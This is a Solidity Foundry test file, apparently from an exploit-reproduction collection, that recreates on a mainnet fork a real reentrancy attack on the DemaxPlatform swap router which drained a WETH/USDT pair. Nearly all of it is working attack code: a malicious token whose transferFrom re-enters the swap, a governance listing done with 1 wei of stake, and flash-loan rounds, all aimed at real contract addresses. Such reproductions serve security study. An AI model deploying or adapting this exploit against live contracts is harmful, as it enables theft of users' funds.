// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : 0.035359 WETH + 54.96 USDT (~113 USD)
// Attacker : https://etherscan.io/address/0x0730a7603273fd0d36f1ece94f38cb4a0b4ed847
// Attack Contract : https://etherscan.io/address/0x1c1b4727b8c03b4e83e71db562153738d0430126
// Vulnerable Contract : https://etherscan.io/address/0x487a0c3fad4e7211bce3effbc5e6edcbb1979ddb
// Attack Tx : https://etherscan.io/tx/0xeea6942870347f39259473daf3e1bc63742fb619f44e6fe1014ecbabbdf4afeb

// @Info
// Vulnerable Contract Code : https://etherscan.io/address/0x487a0c3fad4e7211bce3effbc5e6edcbb1979ddb#code
// Victim : https://etherscan.io/address/0xc0ee572c0a6a560ad40dd3bf8a86d7872b6c1025 (Demax WETH/USDT pair)
//
// DemaxPlatform.swapExactTokensForTokens fixes every hop's output before it pulls the input token. A token's
// transferFrom can re-enter and trade on a later hop's pair; the old output is still paid, and the pair has no k check.
//
// The fork starts before the attacker's preparation transaction (0xf741b771..., block 26743499). The test repeats it: buy
// DGAS with 0.0008 ETH, stake 1 wei, open a listing ballot and vote. vm.roll then passes the 6,500-block ballot.
// The pair loss equals the attack transaction. The profit differs slightly because the last USDT sale uses the Uniswap
// price of the fork block.

interface IDemaxPlatform {
    function swapExactTokensForTokens(uint256, uint256, address[] calldata, address, uint256) external returns (uint256[] memory);
    function addLiquidity(address, address, uint256, uint256, uint256, uint256, uint256) external returns (uint256, uint256, uint256);
}

interface IDemaxGovernance {
    function deposit(uint256) external;
    function listToken(address, uint256, bool, string calldata, string calldata) external returns (address);
    function auditListToken(address) external;
}

interface IDemaxBallot {
    function vote(uint256) external;
    function endBlockNumber() external view returns (uint256);
}

interface IDemaxFactory {
    function createPair(address, address) external returns (address);
}

interface IDemaxSync {
    function sync() external;
}

interface IDemaxVault {
    function flashLoan(address, address[] calldata, uint256[] calldata, bytes calldata) external;
}

interface IDemaxUniRouter {
    function swapExactTokensForTokens(uint256, uint256, address[] calldata, address, uint256) external returns (uint256[] memory);
}

interface IDemaxERC20 {
    function balanceOf(address) external view returns (uint256);
    // no return value: USDT does not return a bool
    function approve(address, uint256) external;
    function transfer(address, uint256) external;
}

interface IDemaxWETH {
    function deposit() external payable;
    function withdraw(uint256) external;
}

address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
address constant DGAS = 0x6E0ddf80c98f9a9862eAB65C7397AE470f56e96f;
address constant PLATFORM = 0x487A0C3fAD4e7211bce3eFFbC5e6EDcBb1979DdB;
address constant FACTORY = 0xA59B837406e2fb1Aa70059447EA439961a8cb50B;
address constant GOVERNANCE = 0xdd43d27ED391B62b7702b1310bAD09607cb1865c;
address constant USDT_DGAS_PAIR = 0x373837899c2Ebe233f7eE7478b7Cf0856e96FD44;
address constant VAULT = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
address constant UNI_ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;

// The attacker's contract is also the listed token "PT".
contract DemaxAttackToken {
    string public constant name = "PairToken";
    string public constant symbol = "PT";
    uint8 public constant decimals = 18;
    uint256 public constant totalSupply = 1_000_000e18;
    mapping(address => uint256) public balanceOf;

    address private immutable owner;
    address private ballot;
    address[] private reentryPath;
    uint256 private reentryIn;
    uint256 private reentryMinOut;
    bool private armed;

    constructor() {
        owner = msg.sender;
        balanceOf[address(this)] = totalSupply;
    }

    receive() external payable {}

    function approve(address, uint256) external pure returns (bool) {
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _move(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        _move(from, to, amount);
        if (armed) {
            armed = false;
            IDemaxPlatform(PLATFORM).swapExactTokensForTokens(reentryIn, reentryMinOut, reentryPath, address(this), block.timestamp);
        }
        return true;
    }

    function _move(address from, address to, uint256 amount) private {
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
    }

    // Stake 1 wei of DGAS, open a listing ballot for this token and cast the only vote.
    function prepare() external payable returns (uint256) {
        IDemaxWETH(WETH).deposit{value: msg.value}();
        IDemaxERC20(WETH).approve(PLATFORM, msg.value);
        IDemaxPlatform(PLATFORM).swapExactTokensForTokens(msg.value, 0, _path(WETH, DGAS), address(this), block.timestamp);
        IDemaxERC20(DGAS).approve(GOVERNANCE, 1);
        IDemaxGovernance(GOVERNANCE).deposit(1);
        ballot = IDemaxGovernance(GOVERNANCE).listToken(address(this), 0, false, "PairToken", "PT");
        IDemaxBallot(ballot).vote(1);
        return IDemaxBallot(ballot).endBlockNumber();
    }

    function attack() external {
        require(msg.sender == owner);
        uint256 held = address(this).balance; // the fork may already hold dust at this address
        IDemaxGovernance(GOVERNANCE).auditListToken(ballot);
        // passes the platform's DGAS-value precondition for USDT
        IDemaxERC20(DGAS).transfer(USDT_DGAS_PAIR, 60_000_000);
        IDemaxSync(USDT_DGAS_PAIR).sync();
        IDemaxFactory(FACTORY).createPair(address(this), USDT);
        IDemaxFactory(FACTORY).createPair(address(this), DGAS);
        IDemaxFactory(FACTORY).createPair(address(this), WETH);
        IDemaxERC20(DGAS).approve(PLATFORM, 5_000_000);
        IDemaxPlatform(PLATFORM).addLiquidity(address(this), DGAS, 1e18, 5_000_000, 0, 0, block.timestamp);
        _flash(71_184_958_026_207_305, 1); // round 1 takes the pair's WETH
        _flash(2_010_581_733_239, 2); // round 2 takes its USDT
        payable(owner).transfer(address(this).balance - held);
    }

    function _flash(uint256 amount, uint256 round) private {
        address[] memory tokens = new address[](1);
        tokens[0] = WETH;
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = amount;
        IDemaxVault(VAULT).flashLoan(address(this), tokens, amounts, abi.encode(round));
    }

    function receiveFlashLoan(address[] calldata, uint256[] calldata amounts, uint256[] calldata, bytes calldata data) external {
        require(msg.sender == VAULT);
        IDemaxERC20(WETH).approve(PLATFORM, 0);
        IDemaxERC20(WETH).approve(PLATFORM, amounts[0]);
        if (abi.decode(data, (uint256)) == 1) _round1(amounts[0]);
        else _round2(amounts[0]);
        uint256 spare = IDemaxERC20(WETH).balanceOf(address(this)) - amounts[0];
        IDemaxWETH(WETH).withdraw(spare);
        IDemaxERC20(WETH).transfer(VAULT, amounts[0]);
    }

    function _round1(uint256 amount) private {
        IDemaxPlatform(PLATFORM).swapExactTokensForTokens(amount, 36_384_378, _path(WETH, USDT), address(this), block.timestamp);
        uint256 usdt = IDemaxERC20(USDT).balanceOf(address(this));
        IDemaxERC20(USDT).approve(PLATFORM, 0);
        IDemaxERC20(USDT).approve(PLATFORM, usdt);
        IDemaxPlatform(PLATFORM).addLiquidity(address(this), USDT, 1e18, 18_375_948, 0, 0, block.timestamp);
        _arm(18_375_949, _path(USDT, WETH));
        address[] memory path = new address[](3);
        (path[0], path[1], path[2]) = (address(this), USDT, WETH);
        IDemaxPlatform(PLATFORM).swapExactTokensForTokens(1_002_006_018_054_162_487_463, 0, path, address(this), block.timestamp);
    }

    function _round2(uint256) private {
        IDemaxPlatform(PLATFORM).addLiquidity(address(this), WETH, 1e18, 1_005_793_800_101, 0, 0, block.timestamp);
        _arm(1_004_787_933_138, _path(WETH, USDT));
        address[] memory path = new address[](3);
        (path[0], path[1], path[2]) = (address(this), WETH, USDT);
        IDemaxPlatform(PLATFORM).swapExactTokensForTokens(1_002_006_018_054_162_487_463, 0, path, address(this), block.timestamp);

        // sell the USDT from both rounds for WETH outside Demax
        uint256 usdt = IDemaxERC20(USDT).balanceOf(address(this));
        IDemaxERC20(USDT).approve(UNI_ROUTER, 0);
        IDemaxERC20(USDT).approve(UNI_ROUTER, usdt);
        IDemaxUniRouter(UNI_ROUTER).swapExactTokensForTokens(usdt, 0, _path(USDT, WETH), address(this), block.timestamp);
    }

    function _arm(uint256 amountIn, address[] memory path) private {
        reentryIn = amountIn;
        reentryPath = path;
        armed = true;
    }

    function _path(address a, address b) private pure returns (address[] memory path) {
        path = new address[](2);
        (path[0], path[1]) = (a, b);
    }
}

contract Demax_exp is BaseTestWithBalanceLog {
    address private constant PAIR = 0xC0EE572c0A6A560ad40dD3bF8a86d7872B6C1025;

    function setUp() public {
        vm.createSelectFork("mainnet", 26_743_498);
        vm.label(PAIR, "Demax WETH/USDT");
        vm.label(PLATFORM, "DemaxPlatform");
    }

    receive() external payable {}

    function testExploit() public balanceLog {
        vm.deal(address(this), 0.0008 ether); // the attacker's own capital
        DemaxAttackToken token = new DemaxAttackToken();
        uint256 endBlock = token.prepare{value: 0.0008 ether}();
        vm.roll(endBlock + 1);

        uint256 wethBefore = IDemaxERC20(WETH).balanceOf(PAIR);
        uint256 usdtBefore = IDemaxERC20(USDT).balanceOf(PAIR);
        uint256 ethBefore = address(this).balance;
        token.attack();

        uint256 wethLost = wethBefore - IDemaxERC20(WETH).balanceOf(PAIR);
        uint256 usdtLost = usdtBefore - IDemaxERC20(USDT).balanceOf(PAIR);
        emit log_named_decimal_uint("Pair lost WETH", wethLost, 18);
        emit log_named_decimal_uint("Pair lost USDT", usdtLost, 6);
        emit log_named_decimal_uint("Attacker profit ETH", address(this).balance - ethBefore, 18);
        assertEq(IDemaxERC20(WETH).balanceOf(PAIR), 3_008_974_570_209, "pair WETH");
        assertEq(IDemaxERC20(USDT).balanceOf(PAIR), 100_000, "pair USDT");
        assertGt(address(this).balance - ethBefore, 0.0008 ether, "profit above the DGAS cost");
    }
}
